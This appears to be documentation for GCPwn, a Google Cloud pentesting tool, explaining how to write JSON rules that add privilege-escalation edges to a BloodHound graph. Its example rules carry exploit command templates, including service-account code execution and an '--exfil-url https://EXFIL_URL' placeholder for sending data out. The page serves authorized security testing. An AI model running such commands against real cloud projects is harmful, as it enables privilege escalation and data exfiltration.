# OpenGraph - Add Your Own Content

Teach GCPwn a new attack path: add a rule to one JSON file, make sure its permissions are mapped, then rebuild the graph.

```bash
# 1. Edit gcpwn/mappings/og_defined_edges.json   (add your rule — see below)
# 2. Make sure every permission it uses is in og_permission_to_roles_map.json
# 3. Rebuild and re-import into BloodHound
modules run process_og_gcpwn_data --expand-inherited --reset --out Bloodhound_Output
```

The rest of this page shows what to put in step 1.

## Table of Contents

- [Files You Edit](#user-content-files-you-edit)
- [Rule File Format](#user-content-rule-file-format)
- [Add Necessary Permission Mapping](#user-content-add-necessary-permission-mapping)
- [Single-Permission Rule](#user-content-single-permission-rule)
- [Combo Rule (multi-permission + actAs)](#user-content-combo-rule-multi-permission--actas)
- [Resource Scope Tokens](#user-content-resource-scope-tokens)
- [Validation Workflow](#user-content-validation-workflow)

## Files You Edit

Two files, both under `gcpwn/mappings/`:

| File | Purpose |
| --- | --- |
| `og_defined_edges.json` | Your rule definitions (added under a **category → subcategory** key) |
| `og_permission_to_roles_map.json` | Permission-to-role map — must list every permission your rule uses |

If a permission your rule needs is missing from `og_permission_to_roles_map.json`, the rule is **silently skipped**.

## Rule File Format

Rules live three levels deep: **`category → subcategory → rule_name`**. The subcategory groups rules by the GCP service they target (`iam`, `compute`, `gke`, …).

```json
{
  "_schema": { ... },
  "priv_escalation": {
    "iam": { "CAN_IMPERSONATE_SA": { ... }, "CAN_CREATE_SA_ACCESS_TOKEN": { ... } },
    "compute": { "RESET_COMPUTE_STARTUP_SA": { ... } },
    "YOUR_SUBCATEGORY": { "YOUR_RULE_NAME": { ... } }
  },
  "sensitive_resource_access": {
    "secretmanager": { "CAN_READ_SECRET_DATA": { ... } },
    "YOUR_SUBCATEGORY": { "YOUR_RULE_NAME": { ... } }
  },
  "storage_read_access": { ... },
  "collapsed_role_edges": { ... }
}
```

Put your rule under the category that fits:

- **`priv_escalation`** — SA impersonation, IAM changes, code-execution paths.
- **`sensitive_resource_access`** — data-read paths like reading secrets.

Only `priv_escalation` (plus the one `default_include` rule `CAN_READ_SECRET_DATA`) loads by default. Everything else in `sensitive_resource_access` and all of `storage_read_access` is opt-in via `--edge-categories` — see [Default Behavior](OpenGraph-Default-Priv-Escalation-Mode#user-content-default-behavior).

There are two rule shapes: **single-permission** and **combo** (below).

<details>
<summary>Schema version & flat-layout note</summary>

`og_defined_edges.json` is schema version 5 (`_schema.version` is `"5"`; v5 added the `default_include` and `sa_token_theft_without_actas` fields). The `_schema` key is documentation only.

The loader also accepts a rule placed directly under the category key (flat layout) and flattens both forms transparently — but the service-grouped `category → subcategory → rule` form keeps the file readable, so prefer it.
</details>

## Add Necessary Permission Mapping

Before your rule can fire, every permission it names must exist in `og_permission_to_roles_map.json`. To generate the mapping for missing permissions:

```bash
# 1. Add the missing permissions (one per line) to the input file:
#    scripts/build_predfined_perm_to_role_input.txt

# 2. Run the helper (needs an authenticated gcloud session):
./scripts/build_predefined_perm_to_roles.sh scripts/build_predfined_perm_to_role_input.txt > perm_to_role_mappings.json

# 3. Merge the new keys from perm_to_role_mappings.json into og_permission_to_roles_map.json
```

## Single-Permission Rule

Fires when **one** permission is found on a binding in scope. The edge goes straight from the binding node to the target resource node.

```json
"CAN_DISABLE_KMS_KEY": {
  "permissions": ["cloudkms.cryptoKeys.update"],
  "on": "kmscryptokey",
  "description": "Update KMS key configuration — can disable, enable, or rotate a key.",
  "example_command": "gcloud kms keys update {target_resource} --primary-version {version} --project {project_id}"
}
```

This says: if any binding grants `cloudkms.cryptoKeys.update` at `kmscryptokey` scope (or a broader scope that inherits down with `--expand-inherited`), draw a `CAN_DISABLE_KMS_KEY` edge from that binding to each matching KMS key.

Fields:

| Field | Required | Purpose |
| --- | --- | --- |
| `permissions` | Yes | The triggering permission(s) |
| `on` | Yes | [Scope token](#user-content-resource-scope-tokens) the rule fires against (e.g. `project`, `kmscryptokey`) |
| `description` | Recommended | Human-readable edge description |
| `example_command` | Recommended | Example exploit command (shown in edge properties) |

More optional fields and their full v5 semantics: [JSON Field Reference](OpenGraph-Developer-Reference#user-content-json-field-reference).

## Combo Rule (multi-permission + actAs)

Fires when a principal holds **two** things at once: a triggering permission **and** `iam.serviceAccounts.actAs` on a target service account (SA). The final edge lands on the **target SA**.

Two `via` modes:

- `via: "capability"` — no existing resource needed (e.g. create a brand-new Cloud Run service).
- `via: "resource"` — a matching resource must already exist (e.g. reset a running VM).

**`via: "capability"` example** (illustrative `MYSERVICE` rule, showing the optional `capability_resource_type` field):

```json
"CREATE_MYSERVICE_AS_SA": {
  "requires": [
    { "permissions": ["myservice.instances.create"], "on": "myserviceinstance" }
  ],
  "edge": "CREATE_MYSERVICE_AS_SA",
  "via": "capability",
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "description": "Create a MyService instance bound to the target SA and invoke it to execute code as that SA.",
  "example_command": "modules run exploit_myservice_as_sa --project-id {project_id} --target-sa {target_sa} --invoke --cleanup",
  "capability_resource_type": "myserviceinstance"
}
```

```
user → HAS_COMBO_BINDING → GCPIamMultiBinding → CREATE_MYSERVICE_AS_SA → GCPIamCapability:myserviceinstance@project:X → CREATE_MYSERVICE_AS_SA → service-account:target@project.iam.gserviceaccount.com
```

**`via: "resource"` example** (same convention, showing `status_in` and `on` on the `requires` group):

```json
"UPDATE_MYSERVICE_AS_SA": {
  "requires": [
    { "permissions": ["myservice.instances.update"], "on": "myserviceinstance", "status_in": ["RUNNING"] }
  ],
  "edge": "UPDATE_MYSERVICE_AS_SA",
  "via": "resource",
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  },
  "description": "Update an existing RUNNING MyService instance to execute code as its attached SA.",
  "example_command": "modules run exploit_myservice_as_sa --project-id {project_id} --instance-name {target_resource} --exfil-url https://EXFIL_URL --mode update"
}
```

```
user → HAS_COMBO_BINDING → GCPIamMultiBinding → UPDATE_MYSERVICE_AS_SA → myserviceinstance:inst-X → UPDATE_MYSERVICE_AS_SA → service-account:target@project.iam.gserviceaccount.com
```

Required fields:

| Field | Purpose |
| --- | --- |
| `requires` | List of permission groups the principal must hold. Each: `{permissions: [...], on: "scope-token", status_in: ["STATUS"]}` (`on` and `status_in` optional). |
| `edge` | The emitted edge type (matches the rule's key name) |
| `via` | `"capability"` (no existing resource) or `"resource"` (resource must exist) |
| `act_as` | Always `{"permissions": ["iam.serviceAccounts.actAs"], "on": "service-account"}` |

### Two-SA Pattern: Named `requires` Groups and `resource_metadata_require`

Some attacks require `actAs` on **two distinct service accounts** at once — a **build SA** (runs Cloud Build) and a **runtime SA** (the target identity). The Cloud Functions gen2 edges are the canonical example.

Add a **named `requires` group** using the `id` field plus `resource_metadata_require` to tell the combo engine which SA must satisfy what gate:

```json
"CREATE_CLOUDRUN_SERVICE_FUNC_AS_SA": {
  "requires": [
    {
      "permissions": ["cloudfunctions.functions.create"],
      "on": "cloudfunction"
    },
    {
      "id": "build_sa",
      "permissions": ["iam.serviceAccounts.actAs"],
      "on": "service-account",
      "resource_metadata_require": {
        "is_cf_v2_build_capable": true
      }
    }
  ],
  "edge": "CREATE_CLOUDRUN_SERVICE_FUNC_AS_SA",
  "via": "capability",
  "act_as": {
    "permissions": ["iam.serviceAccounts.actAs"],
    "on": "service-account"
  }
}
```

How the two-SA requirement works:

| Part | SA required | Gate |
| --- | --- | --- |
| `requires` group with `id: "build_sa"` | Build SA | Must hold `iam.serviceAccounts.actAs` **and** be tagged `is_cf_v2_build_capable` |
| `act_as` block | Runtime SA (TARGET_SA) | Must hold `iam.serviceAccounts.actAs` |

The edge only fires when the principal holds actAs on **both** a build-capable SA **and** the target runtime SA. The two SAs may be the same account (if one SA satisfies both gates) or different accounts.

**Build-capability tags** are applied to SAs during enumeration based on their IAM permissions:

| Tag | Used by | Requirements |
| --- | --- | --- |
| `is_cf_build_capable` | CF gen1 V1 edges | `artifactregistry.repositories.downloadArtifacts` + `uploadArtifacts` + `logging.logEntries.create` |
| `is_cf_v2_build_capable` | CF gen2 / FUNC edges | Same 3 perms **plus** `storage.objects.get` on the `gcf-v2-sources-{project_number}-{region}` staging bucket (or via a role that grants it at project scope, e.g. `roles/cloudbuild.builds.builder`) |

The Compute Engine default SA and any SA with `roles/cloudbuild.builds.builder` satisfy both tags. A custom SA needs the 3 build perms (via custom role or IAM binding) plus a `roles/storage.objectViewer` grant on the auto-created `gcf-v2-sources-*` bucket for `is_cf_v2_build_capable`. See [exploit_cloudfunctions_function_as_sa](Exploit-Module-Reference#user-content-exploit_cloudfunctions_function_as_sa) for the full permission details.

More optional fields and their full v5 semantics: [Combo Field Reference](OpenGraph-Developer-Reference#user-content-combo-field-reference). For the real shipping combo rules (`RESET_COMPUTE_STARTUP_SA`, `CREATE_AND_INVOKE_CLOUDFUNCTION_V1_AS_SA`, …), see the [worked examples](OpenGraph-Developer-Reference#user-content-combo-rules--viaresource-updateexisting-paths).

## Resource Scope Tokens

Use these in `on` (single-permission rules and `requires` entries). Most common:

| Token | Resource type |
| --- | --- |
| `org` | Organization |
| `folder` | Folder |
| `project` | Project |
| `service-account` | IAM service account |
| `computeinstance` | Compute Engine VM |
| `bucket` | Cloud Storage bucket |
| `cloudfunction` | Cloud Function |
| `secrets` | Secret Manager secret |
| `kmscryptokey` | KMS crypto key (canonical; `kmskey` is an accepted alias) |
| `cloudrunservice` | Cloud Run service |
| `k8scluster` | GKE cluster |

<details>
<summary>Full token → resource-type table</summary>

| Token | Resource type |
| --- | --- |
| `org` | Organization |
| `folder` | Folder |
| `project` | Project |
| `computeinstance` | Compute Engine VM |
| `bucket` | Cloud Storage bucket |
| `cloudfunction` | Cloud Function |
| `service-account` | IAM service account |
| `secrets` | Secret Manager secret |
| `kmskeyring` | KMS key ring |
| `kmscryptokey` | KMS crypto key (canonical; `kmskey` is an accepted alias that normalizes to this) |
| `cloudrunservice` | Cloud Run service |
| `cloudrunjob` | Cloud Run job |
| `cloudrunworkerpool` | Cloud Run worker pool |
| `cloudschedulerjob` | Cloud Scheduler job |
| `cloudtasksqueue` | Cloud Tasks queue |
| `composerenv` | Cloud Composer environment |
| `cloudbuildbuild` | Cloud Build build |
| `artifactregistryrepo` | Artifact Registry repository |
| `k8scluster` | GKE cluster |
| `fleetmembership` | GKE Fleet membership |
| `workstation` | Cloud Workstation |
| `apikey` | API key |
| `gitrepolink` | Developer Connect / Git repository link |
| `bigqueryconnection` | BigQuery connection |
| `bigquerydataset` | BigQuery dataset |
| `bigquerytable` | BigQuery table |
| `pubsubtopic` | Pub/Sub topic |
| `pubsubsubscription` | Pub/Sub subscription |
| `cloudsqlinstance` | Cloud SQL instance |
| `spannerinstance` | Cloud Spanner instance |
| `spannerdatabase` | Cloud Spanner database |

</details>

This is a representative list; the authoritative set is the keys of `RESOURCE_TOKEN_TO_NODE_TYPE` in `gcpwn/modules/opengraph/utilities/helpers/graph/normalization.py`. The node types these map to are in [Node/Edge Tables > Service-specific resource node types](OpenGraph-Node-Edge-Tables#user-content-service-specific-resource-node-types).

## Validation Workflow

```bash
# After adding your rule and mapping its permissions, rebuild:
modules run process_og_gcpwn_data --expand-inherited --reset --out Bloodhound_Output
```

Then:

1. Make sure the rule is under the right category/subcategory in `og_defined_edges.json` (e.g. `priv_escalation → yourservice → RULE_NAME`). A new subcategory key is fine.
2. Confirm every permission in the rule is in `og_permission_to_roles_map.json`.
3. Import into BloodHound CE and verify: the edge kind exists with the right name, the path shape matches your rule, and scope/status filters behave (test against a binding you know about).

> **If your edge never appears:** a rule under `sensitive_resource_access` (other than `CAN_READ_SECRET_DATA`) or under `storage_read_access` won't load in the default build — only `priv_escalation` does. Re-run with `--edge-categories <category>` (or `--edge-categories all`) to include it.
